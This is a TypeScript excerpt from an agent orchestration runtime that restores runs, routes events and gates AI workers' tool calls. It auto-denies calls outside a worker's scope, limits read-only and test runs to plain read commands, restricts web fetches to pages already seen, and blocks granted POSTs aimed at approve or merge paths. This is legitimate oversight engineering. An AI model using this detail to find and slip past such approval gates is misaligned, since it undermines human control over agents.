  /// Places for work in a checkout of its own (pools.ts), shared with the
  /// orchestrator. A run holds one from its first step until it stops, for
  /// good or for a person, and waits for one before it goes on. Absent: no limit.
  codePlaces?: CodePlaces;
  /// The same for workers' runs with no checkout. Absent: no limit.
  lightPlaces?: CodePlaces;
  /// Whether a repo has anything for `afterFork` to do. Absent: any may.
  needsReadying?: (projectPath: string) => boolean;
  /// Readies fresh checkouts before the run works in them: the server runs
  /// each connected repo's setup (`npm ci`) there (org/repoSetup.ts), with the
  /// worker the run is for, whose cloud role setup may borrow.
  afterFork?: (checkouts: Array<{ projectPath: string; worktreePath: string }>, progress: (message: string) => void, run: { workerId?: string }) => Promise<void>;
  /// The backends this machine can run. Set, a flow's step on any other
  /// backend moves to one of these at the same tier when its run starts.
  /// Whether a worker runs through its flows' own checkpoints. Set by the
  /// org server from the worker's record; absent: every flow stops at them.
  skipsCheckpoints?: (workerId: UUID) => boolean;
  /// Whether a worker's run here only reads: one that doesn't change code,
  /// working in a repo or workspace. Set by the org server.
  readsOnlyWorker?: (workerId: UUID, projectPath: string) => boolean;
  /// The steps of a flow its worker may always run without asking, as
  /// `step:<id>` grants. Set by the org server; absent: none.
  standingGrants?: (workerId: UUID, flowId: string) => string[];
  backendsAvailable?: () => Promise<Backend[]>;
  /// Reshapes the run's copy of a flow before it starts: the server ends a
  /// worker's flow on a connected repo with its own push (serverFlow.ts).
  reshapeFlow?: (flow: Flow, args: { projectPath: string; workerId?: string }) => Flow;
  /// Said at the end of every step's instructions in this run: how the
  /// server handles git for a connected repo (org/wire.ts). Absent: nothing.
  runNote?: (run: FlowRun) => string | undefined;

  constructor(
    private runner: RunnerManager,
    private emit: (event: MainToRendererEvent) => void,
    private getProjects: () => Project[],
    private getSettings: () => AppSettings,
    private getWorkspaces: () => Workspace[] = () => [],
    /// Where a cost-ceiling abort announces itself. Optional with a no-op
    /// default for the same reason `getWorkspaces` is: this class is
    /// constructed POSITIONALLY in 20+ test files, several of which pass
    /// only four arguments. A required 6th parameter would touch every one
    /// of them for no test-relevant reason.
    ///
    /// Live callers hand in a notifier that is ALREADY webhook-wrapped
    /// (`showDesktopNotification` in main; `withWebhookNotify(...)` in the
    /// CLI), so a ceiling breach reaches a desktop toast and the outbound
    /// webhook without this class knowing either exists. Do not wrap it
    /// again here — see the one-wrap-per-path rule at `cli/engines.ts`.
    private notify: (args: { title: string; body: string }) => void = () => {},
  ) {
    // Restore checkpointed runs from prior sessions. `loadAllRuns` demotes
    // any `running` entry to 'aborted' (it died mid-step, its subprocess is
    // gone), so what comes back is done, aborted, archived, watching, or
    // paused. A paused run is resumable via `resumeRun`, which starts the
    // next step fresh — no live subprocess required.
    for (const run of loadAllRuns()) {
      if (recoverMissingWorktree(run)) saveRun(run);
      // Bring its line in the all-time log up to date: one written under an
      // older rule (a resumed conversation's whole total as the run's cost)
      // is rewritten from the run itself, so budgets read right after an
      // upgrade. A no-op for a line that already matches — an index lookup.
      appendRunSummary(run);
      // Re-running an external step after a crash is still an external
      // effect and may duplicate a partially-completed send/push/update.
      // Restore it at the approval boundary, not under the generic one-click
      // interrupted retry path.
      if (run.workerId && run.state.kind === 'paused' && run.state.reason === 'interrupted') {
        const interruptedStepId = run.state.nextStepId;
        const interruptedStep = run.flowSnapshot.steps.find(
          (step) => step.id === interruptedStepId,
        );
        // A step someone already approved keeps that approval across a
        // restart, unless re-running it could repeat what it did outside:
        // a write to a service, or shipping. A research step (shell, web,
        // reads) asking again after every restart was all a person saw.
        const approvedAlready =
          !!interruptedStep &&
          (run.externalActionApprovedStepId === interruptedStep.id || runGrantCovers(run, interruptedStep)) &&
          interruptedStep.role !== 'shipper' &&
          !(interruptedStep.tools ?? []).some((t) => t.startsWith('mcp__') && !isReadOnlyMcpTool(t));
        if (
          interruptedStep &&
          !run.allowExternalActions &&
          !approvedAlready &&
          resolveStepEffect(interruptedStep) === 'external'
        ) {
          run.state = {
            kind: 'paused',
            nextStepId: interruptedStep.id,
            reason: 'externalAction',
          };
          saveRun(run);
        }
      }
      this.runs.set(run.id, run);
      // Seed conversation→run routing for restored non-terminal runs so
      // `observeEvent` can resolve their conversations again. Without this,
      // hijack-chatting the prior participant during a restored `preStep`
      // pause wouldn't be captured (`pauseChatHappened` never set), so the
      // finalize-on-Continue round-trip couldn't fold that chat into the
      // artifact. `executeStep`/`watchTick` re-register on their own once
      // the run advances, but the pause window needs routing up front.
      if (run.state.kind === 'paused' || run.state.kind === 'watching') {
        for (const convId of Object.values(run.conversationIds)) {
          this.convIdToRun.set(convId, run.id);
        }
      }
    }
    // If any restored run is still `watching`, re-arm the sweep so its poll
    // loop resumes. The watcher's subprocess is dead, but its conversation
    // session persists, so the next tick's `runner.send` warm-resumes it.
    if (Array.from(this.runs.values()).some((r) => r.state.kind === 'watching')) {
      this.ensureWatchTimer();
    }
  }

  /// Called from main/index.ts's wrapped emit BEFORE every event is sent
  /// to the renderer. Lets the runtime tap stream events targeted at its
  /// tracked step conversations.
  observeEvent(event: MainToRendererEvent): void {
    // Capture sessionId for flow conversations regardless of whether the
    // runtime is mid-step. The CLI emits `sessionConfigured` once per
    // subprocess; persisting it on the FlowRun lets the renderer resume
    // the participant's transcript via `runner:loadHistory` after an
    // app restart (without it, ChatView shows the artifact but no chat).
    if (event.type === 'sessionConfigured') {
      const runId = this.convIdToRun.get(event.conversationId);
      if (runId) {
        const run = this.runs.get(runId);
        if (run) {
          const participantId = Object.entries(run.conversationIds).find(
            ([, cid]) => cid === event.conversationId,
          )?.[0];
          if (participantId) {
            const existing = run.sessionIdsByParticipant?.[participantId];
            // Only let a NEW session id REPLACE an existing one while the
            // runtime is actively executing THIS participant's step.
            // Otherwise this `sessionConfigured` comes from a hijack/side
            // chat — the user talking to the participant during a pause or
            // after the run settled. If that hijack started a fresh session
            // (e.g. it didn't resume), letting it overwrite the pointer
            // discards the step's real transcript, and the chat panel then
            // shows only the hijack turn ("can't see the step history").
            // We still SET the pointer when there's none yet, so a
            // hijack-only participant that never ran a step is resumable.
            const st = run.state;
            const executingThisParticipant =
              st.kind === 'running' &&
              run.flowSnapshot.steps.find((s) => s.id === st.currentStepId)?.participantId ===
                participantId;
            if (existing !== event.sessionId && (!existing || executingThisParticipant)) {
              run.sessionIdsByParticipant = {
                ...(run.sessionIdsByParticipant ?? {}),
                [participantId]: event.sessionId,
              };
              this.checkpoint(run);
              this.emitRunUpdate(run);
            }
          }
        }
      }
      // fall through — other observers (none today) might also care
    }
    if (event.type === 'stream') {
      const runId = this.convIdToRun.get(event.conversationId);
      if (!runId) return;
      const run = this.runs.get(runId);
      if (!run) return;
      this.markStepActivity(runId);
      if (this.keepRunChanges && run.workerId && !run.trial) this.noteChanges(run, event.events);

      // An unattended worker with no grant for external actions runs under
      // `acceptEdits` (see resolvePermissionMode), which keeps the approval
      // broker wired instead of bypassing it — so a call outside the step's
      // declared allowlist routes to mcp__overcli__approve and waits for a
      // human to click Allow/Deny. Nobody is watching a nightly shift, so
      // that wait is forever. Auto-deny it: the CLI gets a clean refusal it
      // can report or work around, instead of the run hanging in `running`.
      // EXCEPT the one step the user just approved via the externalAction
      // pause (see resumeRunInner) — that is a real human clicking Continue,
      // and auto-denying it anyway would silently discard their approval.
      // The approval covers that step, as the card says, until it finishes
      // (onStepFinished clears it). It used to cover one call: a research
      // step's second shell command was refused, and the person who had just
      // approved it was asked again.
      const currentStepId = run.state.kind === 'running' ? run.state.currentStepId : undefined;
      // A worker's tool scope comes first: outside it is no, whoever approved
      // the step. Inside it, a worker trusted to act needs no click (its run
      // is only routed here because of the scope); one without the grant
      // falls through to the rule below.
      const scopes = this.scopesOf(run);
      if (scopes) {
        for (const ev of event.events) {
          if (ev.kind.type !== 'permissionRequest' || ev.kind.info.decided) continue;
          const tool = ev.kind.info.toolName;
          const allowed = inToolScope(scopes, tool);
          if (allowed && !run.allowExternalActions) continue;
          log('info', 'flows.permission', `${allowed ? 'allowed' : 'refused'} "${tool}" for worker run ${runId} (tool scope)`);
          const note = allowed ? 'Allowed: within this worker’s tools.' : scopeRefusal(scopes, tool, run.workerName ?? 'This worker');
          this.runner.respondPermission(event.conversationId, ev.kind.info.requestId, allowed, undefined, undefined, undefined, allowed ? undefined : refusalForModel(note));
          ev.kind.info.decided = allowed ? 'allow' : 'deny';
          ev.kind.info.decidedBy = 'policy';
          ev.kind.info.decisionNote = note;
        }
      }
      // A test run: a call of a tool that only reads goes on, and so does the
      // app under test. Anything else is refused and kept, to show its manager.
      if (run.trial) {
        for (const ev of event.events) {
          if (ev.kind.type !== 'permissionRequest' || ev.kind.info.decided) continue;
          const tool = ev.kind.info.toolName;
          if (!tool.startsWith('mcp__')) continue;
          const allow = trialAllowsMcp(tool);
          if (!allow) run.trialHeld = [...(run.trialHeld ?? []), { tool, input: JSON.stringify(ev.kind.info.toolInput ?? {}).slice(0, 2000) }].slice(-20);
          log('info', 'flows.permission', `${allow ? 'allowed' : 'held back'} "${tool}" in test run ${runId}`);
          this.runner.respondPermission(event.conversationId, ev.kind.info.requestId, allow, undefined, undefined, undefined, allow ? undefined : TRIAL_REFUSAL);
          ev.kind.info.decided = allow ? 'allow' : 'deny';
          ev.kind.info.decidedBy = 'policy';
          ev.kind.info.decisionNote = allow ? 'Allowed: a test run may read, and use the app under test.' : 'Held back: this is a test run, so nothing outside changes.';
          this.checkpoint(run);
        }
      }
      // A reader (readsOnly): it may write only in its own files folder, and
      // run only shell lines that read. Whatever its trust: these are the
      // shared repos everyone's runs start from.
      if (run.readsOnly) {
        const roots = [run.projectPath, ...(run.workspaceWorktrees ?? []).map((m) => m.worktreePath)];
        const own = run.workerId ? workerFilesDir(run.workerId) : null;
        // A test run reads as its real run does: a step that grants
        // `git fetch` (a review fetching the pull request) may fetch here too.
        const stepTools = run.flowSnapshot.steps.find((s) => s.id === currentStepId)?.tools ?? [];
        const fetches = !!run.trial && grantsGitFetch(stepTools);
        // And the git reads its step grants (`Bash(git diff:*)`) take the
        // flags they would in the real run, which approves them ahead; a test
        // run only strips that so each line reaches this check. Without it a
        // review's `git diff --function-context A...B` was refused here and
        // ran in every real run of the same flow.
        const grantedGit = run.trial ? grantedGitSubcommands(stepTools) : undefined;
        for (const ev of event.events) {
          if (ev.kind.type !== 'permissionRequest' || ev.kind.info.decided) continue;
          const tool = ev.kind.info.toolName;
          if (tool !== 'Bash' && !READER_CHECKED.has(tool)) continue;
          const allow = readerAllows(tool, ev.kind.info.toolInput, run.projectPath, roots, own, { fetches, ...(grantedGit?.size ? { grantedGit } : {}) });
          const note = tool === 'Bash'
            ? run.trial
              ? `Refused by policy, not by a person: this is a test run, so only shell commands that read run here (git diff, git log, git show, git blame, git grep, rg, grep, ls, cat${fetches ? ', git fetch' : ''}; cd into a folder first if you like). No writing to files with >, no $(...), no -c config. Run what you need as plain reads. If something still could not be read, say it was not checked; do not guess its answer from other sources.`
              : 'Refused by policy, not by a person: this worker reads code and does not change it, so only shell commands that read run here (git log, git show, git blame, git grep, rg, grep, ls, cat; cd into a folder first if you like). Run what you need as plain reads, and say in your reply if something could not be read.'
            : `Refused by policy, not by a person: this worker reads code and does not change it, so it can't write in the repos. To keep a file, write it in your own files folder (${own ?? 'not set up'}) and name its full path in your reply.`;
          log('info', 'flows.permission', `${allow ? 'allowed' : 'refused'} "${tool}" for reader run ${runId}`);
          this.runner.respondPermission(event.conversationId, ev.kind.info.requestId, allow, undefined, undefined, undefined, allow ? undefined : note);
          ev.kind.info.decided = allow ? 'allow' : 'deny';
          ev.kind.info.decidedBy = 'policy';
          ev.kind.info.decisionNote = allow ? 'Allowed: a read.' : (run.trial ? 'Refused: a test run only reads here.' : 'Refused: this worker only reads here.');
        }
      }
      // Safe fetches (safeFetch.ts): a page it may open is one it was shown
      // — its ask, a search result, a page it read — or the org's own site.
      if (fetchesChecked()) {
        seedOnce(runId, run.userPrompt ?? '');
        for (const ev of event.events) {
          if (ev.kind.type === 'toolResult') for (const r of ev.kind.results) noteSeen(runId, r.content);
          if (ev.kind.type !== 'permissionRequest' || ev.kind.info.decided || ev.kind.info.toolName !== 'WebFetch') continue;
          const approved = !!run.externalActionApprovedStepId && run.externalActionApprovedStepId === currentStepId;
          const verdict: FetchVerdict = approved ? { allow: true, why: 'its step was approved' } : judgeFetch(runId, ev.kind.info.toolInput);
          const info = ev.kind.info;
          info.decided = verdict.allow ? 'allow' : 'deny';
          info.decidedBy = 'policy';
          info.decisionNote = verdict.allow ? `Allowed: ${verdict.why}${verdict.lookup ? ', once its name resolves' : ''}.` : `Refused: ${verdict.why}.`;
          // A public name is resolved before the allow is sent: one that
          // points inside is refused after all, and the record says so.
          // The card already went out marked allowed, so the settled label
          // is sent again (same event id: the renderer replaces it).
          const { conversationId } = event;
          const card = ev;
          void judgeFetchResolved(verdict).then((v) => {
            if (verdict.lookup) {
              info.decided = v.allow ? 'allow' : 'deny';
              info.decisionNote = v.allow ? `Allowed: ${v.why}.` : `Refused: ${v.why}.`;
              this.emit({ type: 'stream', conversationId, events: [card] });
            }
            log('info', 'flows.permission', `${v.allow ? 'allowed' : 'refused'} WebFetch for run ${runId} (safe fetch: ${v.why})`);
            this.runner.respondPermission(conversationId, info.requestId, v.allow, undefined, undefined, undefined, v.allow ? undefined : v.note);
          });
        }
      }
      if (run.workerId && !run.allowExternalActions) {
        for (const ev of event.events) {
          if (ev.kind.type === 'permissionRequest' && !ev.kind.info.decided) {
            const current = run.flowSnapshot.steps.find((s) => s.id === currentStepId);
            const approvedStep = (!!run.externalActionApprovedStepId && run.externalActionApprovedStepId === currentStepId) || (!!current && runGrantCovers(run, current));
            // A tool call that only reads acts on nothing: a team piece
            // looking up its tracker is what it was put on the team to do,
            // and the step's tools never list every lookup. Its scope, if it
            // has one, was checked just above.
            // So is a shell line that only reads inside the run's own folder
            // (`git log`, `rg`, `ls`): nobody needs to approve a look.
            const roots = [run.projectPath, ...(run.workspaceWorktrees ?? []).map((m) => m.worktreePath)];
            // A read of a tool it doesn't hold is not a look around: it is a
            // tool nobody gave it, on the server's credentials.
            const read = readsOnlyWithin(ev.kind.info.toolName, ev.kind.info.toolInput, run.projectPath, roots)
              && this.holdsMcpServer(run, current, ev.kind.info.toolName);
            // A step the grant names may use the tools it lists, by name or
            // by server (`mcp__tracker`): the ticket follow-up's tracker,
            // nothing else.
            // A call guard (setCallGuard) may narrow one by what it is
            // given: a host's generic POST, granted to post a comment, that
            // aims at an approve or merge path is not let through ahead.
            const guarded = !!current && this.callGuard?.({ stepId: current.id, tool: ev.kind.info.toolName, input: ev.kind.info.toolInput, run }) === false;
            const named = !!current && !guarded && stepGrantAllows(run, current, ev.kind.info.toolName);
            // One of its role's tools: its job, so no step has to list it,
            // once a person approved the run or its manager always allows it.
            const server = parseMcpToolName(ev.kind.info.toolName)?.server;
            const ofRole = !!server && (run.roleTools ?? []).some((t) => mcpServerKey(t) === server);
            const roleCleared = ofRole && run.roleToolsCleared === true;
            // A message through the server: an outside action, so a person
            // approved the run, or its manager always allows its role's tools.
            const isNotify = server === mcpServerKey(SERVER_TOOL);
            const notifyOk = isNotify && (run.launchApproved === true || run.roleToolsCleared === true);
            const allow = approvedStep || read || named || roleCleared || notifyOk;
            log(
              'info',
              'flows.permission',
              `auto-${allow ? 'approved' : 'denied'} "${ev.kind.info.toolName}" for worker run ${runId} (${read && !approvedStep ? 'reads only' : 'no grant for external actions'})`,
            );
            const tool = ev.kind.info.toolName;
            // Told "denied by user", a member reported the files it couldn't
            // open as locked, and the room went looking for a permissions
            // problem. Say what it is: the tool isn't on its list.
            this.runner.respondPermission(
              event.conversationId,
              ev.kind.info.requestId,
              allow,
              undefined,
              undefined,
              undefined,
              allow
                ? undefined
                : tool === 'Bash'
                  // Not "don't retry": a shell refused once for a loop or a
                  // write still runs plain reads, and a code reader that gave
                  // up on it after one refusal never read any history.
                  ? 'Refused by policy, not by a person: that shell command is not one this work may run without approval. This is not a file-permission or access problem. Commands that only read inside your folders still run: git log, git show, git blame, git grep, rg, grep, ls, cat, with cd into a folder first if you like. A loop, a variable, $(…), or anything that writes is refused. Run what you need as plain reads like those, and say in your reply if something still could not be read.'
                  : isNotify
                    ? refusalForModel('Sending a message is an outside action, and this run started on its own without its manager allowing that. Say in your reply who should be told, and what.')
                  : guarded
                    ? refusalForModel(`${tool} is given to this step only to post a comment on a pull request, and this call does something else. Say in your reply what you meant to do; a person can do it.`)
                  : ofRole
                    ? refusalForModel(`${tool} is one of this worker's tools, but this run started on its own and its manager hasn't allowed its tools in runs like that. Say what you were about to do; its manager can approve the work, or turn on "Always allow its role's tools".`)
                    : server
                      ? refusalForModel(`${tool} is refused because this worker doesn't have the ${server} tool: it isn't one of its own tools or its role's. Its manager can give it ${server}, or a role that has it, and send the work again. Editing a flow isn't needed. Say in your reply what you were about to do.`)
                      : refusalForModel(`${tool} is not among the tools this work was given (the worker's flow does not list it).`),
            );
            // Say so on the event itself before it reaches the renderer (this
            // tap runs first, on the same object). Otherwise the card offered
            // Allow for a call that was already refused, and clicking it
            // marked the card allowed while the model was told no.
            ev.kind.info.decided = allow ? 'allow' : 'deny';
            ev.kind.info.decidedBy = 'policy';
            ev.kind.info.decisionNote = allow
              ? approvedStep ? 'Allowed: you approved this step.' : notifyOk && !read ? 'Allowed: a message through the server, in a run that may send one.' : roleCleared && !read ? 'Allowed: a tool of its role, in a run that may use it.' : 'Allowed: a tool call that only reads.'
              : guarded
                ? `Denied automatically: this step may use ${tool} only to post a pull request comment.`
                : `Denied automatically: this worker has no grant for external actions, and the step does not list ${tool} in its tools.`;
            if (!allow && !(run.refusedTools ?? []).includes(tool)) run.refusedTools = [...(run.refusedTools ?? []), tool];
            // One it has, refused only because nobody let this run use it:
            // a different fix from one it lacks (orgTuning.ts).
            if (!allow && ofRole && server && !(run.refusedHeld ?? []).includes(server)) run.refusedHeld = [...(run.refusedHeld ?? []), server];
            this.checkpoint(run);
          }
        }
      }

      // Capture the latest non-partial assistant text per participant,
      // regardless of run state. Hijack replies during a `preStep` pause
      // flow through here too — and `resumeRun` reads this map to
      // re-extract the refined artifact before advancing.
      const participantId = Object.entries(run.conversationIds).find(
        ([, cid]) => cid === event.conversationId,
      )?.[0];
      if (participantId) {
        const key = `${runId}:${participantId}`;
        for (const ev of event.events) {
          if (
            ev.kind.type === 'assistant' &&
            !ev.kind.info.isPartial &&
            !ev.reviewer &&
            ev.kind.info.text
          ) {
            this.latestAssistantTextByParticipant.set(key, ev.kind.info.text);
            // Any assistant message that lands while the run is paused
            // counts as hijack chat — the user said something to the
            // participant and got a reply. `resumeRun` reads this flag
            // to decide whether to ask the participant for a finalized
            // <output> before advancing.
            if (run.state.kind === 'paused') {
              this.pauseChatHappened.add(key);
            }
            // Waiter resolution lives in the `running:false` branch
            // below (not here). Resolving on the first assistant message
            // lets `finalizeAndAdvance` advance to the next step while
            // the prior conv is still streaming — its delayed
            // `running:false` then misfires as a step boundary on the
            // already-running next step and re-pauses the run.
          }
        }
      }

      // Watch tick: while a run is `watching` and a tick is in flight,
      // accumulate the watcher participant's reply so `onWatchTickFinished`
      // can parse the <watch_report> from it. A watch tick isn't a step, so
      // it has its own buffer rather than touching `stepBuffers`.
      if (run.state.kind === 'watching' && this.watchTicking.has(runId)) {
        // Detect runs on a throwaway conversation, answer on the participant's
        // (see `watchDetectConv`) — a tick's reply can arrive on either.
        const watcherConv = run.conversationIds[run.state.watch.participantId];
        const detectConv = this.watchDetectConv.get(runId);
        if (watcherConv === event.conversationId || detectConv === event.conversationId) {
          let acc = this.watchBuffers.get(runId) ?? '';
          for (const ev of event.events) {
            if (
              ev.kind.type === 'assistant' &&
              !ev.kind.info.isPartial &&
              !ev.reviewer &&
              ev.kind.info.text
            ) {
              acc += ev.kind.info.text + '\n';
            }
          }
          this.watchBuffers.set(runId, acc);
        }
        return;
      }

      // Only capture buffer state while the runtime is actually running a
      // step — user hijacks (chat between steps, or after a pause) flow
      // through the same conv but shouldn't pollute the current step's
      // artifact buffer.
      if (run.state.kind !== 'running') return;
      const buf = this.stepBuffers.get(runId);
      if (!buf) return;
      for (const ev of event.events) {
        if (ev.kind.type === 'assistant' && !ev.kind.info.isPartial) {
          // Skip reviewer-origin events — those are the critic talking,
          // not the worker. Their text shouldn't end up in the artifact.
          if (ev.reviewer) continue;
          if (ev.kind.info.text) buf.assistantText += ev.kind.info.text + '\n';
          if (ev.kind.info.usage) {
            buf.usage.inputTokens += ev.kind.info.usage.inputTokens;
            buf.usage.outputTokens += ev.kind.info.usage.outputTokens;
            buf.usage.cacheReadInputTokens += ev.kind.info.usage.cacheReadInputTokens;
            buf.usage.cacheCreationInputTokens += ev.kind.info.usage.cacheCreationInputTokens;
          }
        } else if (ev.kind.type === 'result') {
          // result.totalCostUSD is cumulative for the conv; just take
          // the latest reported value rather than summing.
          if (typeof ev.kind.info.totalCostUSD === 'number') {
            buf.costUSD = ev.kind.info.totalCostUSD;
            this.accrueRunCost(run, event.conversationId, ev.kind.info.totalCostUSD);
          }
        }
      }
      return;
    }
    if (event.type === 'running') {
      const activeRunId = this.convIdToRun.get(event.conversationId);
      if (activeRunId) this.markStepActivity(activeRunId);
    }
    if (event.type === 'running' && event.isRunning === false) {
      const runId = this.convIdToRun.get(event.conversationId);
      if (!runId) return;
      const run = this.runs.get(runId);
      if (!run) return;
      // A synthetic finalize turn (resumeRun → finalizeAndAdvance) pulses
      // the pipeline pill on the prior step. Its `running:false` is not a
      // real step boundary — resolve the awaiting finalize promise (so
      // the runtime advances to the next step) and return. Doing this
      // here rather than on the first assistant message guarantees the
      // synthetic conv has fully drained before we kick off the next
      // step, otherwise the prior conv's later `running:false` would
      // misfire as a step finish on the just-started next step (empty
      // buffer → no <output> → pause-on-failure → banner reappears).
      const participantId = Object.entries(run.conversationIds).find(
        ([, cid]) => cid === event.conversationId,
      )?.[0];
      if (participantId) {
        const waiter = this.finalizeWaiters.get(`${runId}:${participantId}`);
        // Same rule as a step's end, below: a "turn over" while the runner
        // still owes the conversation a turn is a relaunched process's
        // leftovers. Taken as the end of a finished run's follow-up (a CI
        // fix, a reply), it was read as "said nothing, changed nothing" 70 ms
        // in, while the worker went on working unheard.
        if (waiter && this.runner.isTurnPending?.(event.conversationId)) {
          log('info', 'flows.runtime', `run=${runId} conv=${event.conversationId} follow-up idle ignored: a turn is still pending`);
          return;
        }
        if (waiter) {
          this.finalizeWaiters.delete(`${runId}:${participantId}`);
          waiter();
          return;
        }
      }
      // Watch tick finished: the watcher participant's turn drained. Parse
      // its report, advance the cursor, notify/escalate, and schedule the
      // next tick. Guarded on `watchTicking` so a stray running:false on the
      // watcher conv (e.g. a user hijack) doesn't misfire as a tick finish.
      if (run.state.kind === 'watching') {
        if (this.watchTicking.has(runId)) {
          const watcherConv = run.conversationIds[run.state.watch.participantId];
          if (watcherConv === event.conversationId) {
            this.onWatchTickFinished(runId);
          }
        }
        return;
      }

      // Only react when the runtime itself is mid-step. running:false on a
      // user hijack turn should NOT finish the step — that would extract
      // an artifact from a chat reply.
      if (run.state.kind !== 'running') return;
      // Guard against a late-arriving running:false from a DIFFERENT conv
      // than the one the current step is running on. After
      // finalizeAndAdvance resolves its waiter and advances to the next
      // step, a stray running:false from the prior conv (or any earlier
      // in-flight turn) would otherwise misfire here as a step boundary
      // on the now-current step — extracting from its empty buffer,
      // failing the step, and re-pausing the run with reason='failure'
      // (the banner the user sees re-appear).
      const currentStepId = run.state.currentStepId;
      const currentStep = run.flowSnapshot.steps.find((s) => s.id === currentStepId);
      if (!currentStep) return;
      // Keyed the same way `executeStep` minted it — a step with a blank
      // participantId is filed under its own id, and looking it up by the
      // blank key would never match, so the step's own `running: false`
      // would be discarded and the run would hang on it forever.
      const currentConvId = run.conversationIds[stepParticipantKey(currentStep)];
      if (currentConvId !== event.conversationId) return;
      // A "turn over" while the runner still owes this conversation a turn
      // (a send preparing its launch, or a process mid-turn) is not about
      // the step's turn: it is a relaunched process's leftovers, or an earlier
      // turn's. Taken as the step's end, it fails the step off an empty buffer
      // a moment after the send ("produced no <output>"), and the real reply
      // lands on a paused run. The step's own end comes with its result.
      if (this.runner.isTurnPending?.(event.conversationId)) {
        log('info', 'flows.runtime', `run=${runId} step=${currentStepId} conv=${event.conversationId} idle ignored: a turn is still pending`);
        return;
      }
      const completionKey = `${runId}:${currentStepId}`;
      if (this.completingSteps.has(completionKey)) return;
      log('info', 'flows.runtime', `run=${runId} step=${currentStepId} conv=${event.conversationId} finished by idle; buffer=${this.stepBuffers.get(runId)?.assistantText.length ?? 0} chars`);
      this.completingSteps.add(completionKey);
      void this.onStepFinished(runId, currentStepId).catch((err) => {
        log('error', 'flows.runtime', `Failed to finish run ${runId} step ${currentStepId}: ${(err as Error).message}`);
      });
    }
  }

  async startRun(
    args: FlowRuntimeStartArgs,
  ): Promise<{ ok: true; runId: UUID } | { ok: false; error: string; preflight?: PreflightResult }> {
    // A worker's run on an everyday project gets a bare folder, not a checkout.
    const checksOut = (args.runIn === 'worktree' || !!args.existingBranch?.trim()) && !(args.workerId && hasEverydayMarker(args.projectPath));
    const places = checksOut ? this.codePlaces : args.workerId ? this.lightPlaces : undefined;
    if (!places || args.codePlace) return this.startRunNow(args);
    // Started on its own (a schedule, the launcher): before the checkout and
    // its setup, which cost the box as much as the run does.
    const codePlace = `start:${randomUUID()}`;
    if (!places.tryTake(codePlace)) {
      log('info', 'flows.runtime', `${args.flowId} waits for a place: ${places.running} going, the limit is ${places.cap}`);
      this.emitLaunchProgress(args.projectPath, { completed: 0, total: 1, message: 'Waiting for a place on the server…' });
      await places.take(codePlace);
    }
    try {
      return await this.startRunNow({ ...args, codePlace });
    } finally {
      // The run's by now, unless it never started.
      places.release(codePlace);
    }
  }

  private async startRunNow(
    args: FlowRuntimeStartArgs,
  ): Promise<{ ok: true; runId: UUID } | { ok: false; error: string; preflight?: PreflightResult }> {
    const existingBranch = args.existingBranch?.trim();
    if (existingBranch && !args.adoptWorktrees) {
      const resolved = this.existingWorktrees(args.projectPath, existingBranch);
      if (!resolved.ok) return resolved;
      args = { ...args, runIn: 'worktree', baseBranch: undefined, adoptWorktrees: resolved.adopt };
    }
    const projectPaths = this.getProjects().map(p => p.path);
    const flows = loadAllFlows({ projectPaths });
    const found = flows.find(f => f.id === args.flowId);
    if (!found) return { ok: false, error: `Flow "${args.flowId}" not found.` };
    const flow = await this.onBackendsHere(this.reshapeFlow?.(found, { projectPath: args.projectPath, ...(args.workerId ? { workerId: args.workerId } : {}) }) ?? found);
    if (flow.steps.length === 0) return { ok: false, error: 'Flow has no steps.' };

    // A worker-owned worktree run must not smuggle an output back into the
    // persistent source project/workspace by naming an absolute destination.
    // The run gets an isolated cwd below; relative output belongs there and is
    // filed into the worker's cabinet on completion. Refuse the launch before
    // minting worktrees when the candidate itself still asks for a source-root
    // write. (The per-step boundary in buildStepPrompt covers downstream steps
    // that might otherwise derive such a destination from their artifacts.)
    if (
      args.workerId &&
      args.runIn === 'worktree' &&
      workerPromptWritesToPersistentRoot(args.userPrompt, args.projectPath)
    ) {
      return {
        ok: false,
        error:
          'Worker flow refused: its prompt asks to write into the persistent project/workspace. ' +
          'Use a relative output path so the file stays in the disposable run root and is filed ' +
          "into the worker's cabinet after completion.",
      };
    }

    // Preflight: every backend healthy, every model reachable, the cwd
    // exists, every step has tools, etc. We bail before spinning up any
    // subprocess so the user sees a clear listed problem instead of a
    // cryptic CLI error mid-run.
    const settings = this.getSettings();
    const preflight = await preflightRun({ flow, projectPath: args.projectPath, settings });
    if (!preflight.ok) {
      return {
        ok: false,
        error: 'Preflight failed:\n' + formatPreflight(preflight),
        preflight,
      };
    }

    const runId = randomUUID();

    // If `runIn === 'worktree'`, mint worktrees off `baseBranch` and
    // route the step subprocesses through them. Two shapes:
    //   - Single-project run: one worktree, used as `cwd` directly.
    //   - Workspace run: one worktree PER member project, surfaced
    //     through a coordinator symlink root (the same primitive
    //     workspace-agent uses). The root becomes the run's cwd; the
    //     steps see a workspace-shaped tree that's fully isolated from
    //     the user's main checkouts.
    let cwd = args.projectPath;
    let scratchRoot = false;
    let onlyPrRepos = false;
    let adopted: boolean | 'batch' = false;
    let worktreeMeta: { worktreePath: string; branchName: string } | undefined;
    let workspaceWorktrees:
      | Array<{ name: string; projectPath: string; worktreePath: string; branchName: string }>
      | undefined;
    // A worker on an everyday project still gets a disposable run root — the
    // folder itself stays read-only to the run — but not a git worktree. The
    // project is a repo only so Undo works; nothing a run makes is ever
    // merged back (Overcli files the finished documents into the folder), so
    // a worktree there only left a `feature/…` branch behind per run and a
    // checkout's worth of waiting at launch.
    const everydayScratch =
      args.runIn === 'worktree' &&
      !!args.workerId &&
      hasEverydayMarker(args.projectPath) &&
      !this.getWorkspaces().some((w) => w.rootPath === args.projectPath);
    if (everydayScratch) {
      // A bare folder: the coordinator helper would also write a workspace's
      // context files in here, and anything in this folder is a candidate
      // deliverable.
      const root = coordinatorRootPath(runId);
      try {
        mkdirSync(root, { recursive: true });
      } catch (err) {
        return { ok: false, error: `Failed to make the run folder: ${(err as Error).message}` };
      }
      cwd = root;
      scratchRoot = true;
    } else if (args.runIn === 'worktree' && args.adoptWorktrees) {
      const { branch, repos } = args.adoptWorktrees;
      const gone = repos.find((r) => !existsSync(r.worktreePath));
      if (repos.length === 0 || gone) {
        return { ok: false, error: `The ${branch} checkout${gone ? ` for ${gone.name}` : ''} is gone.` };
      }
      const isWorkspace = this.getWorkspaces().some((w) => w.rootPath === args.projectPath);
      if (isWorkspace) {
        // The same shape as a forked workspace run — a symlink root over one
        // worktree per member — so everything downstream reads it alike. A
        // team's worktree folders are unique per task, so they name the links;
        // a batch's share one name across repos, so the projects name them.
        const folders = repos.map((r) => basename(r.worktreePath));
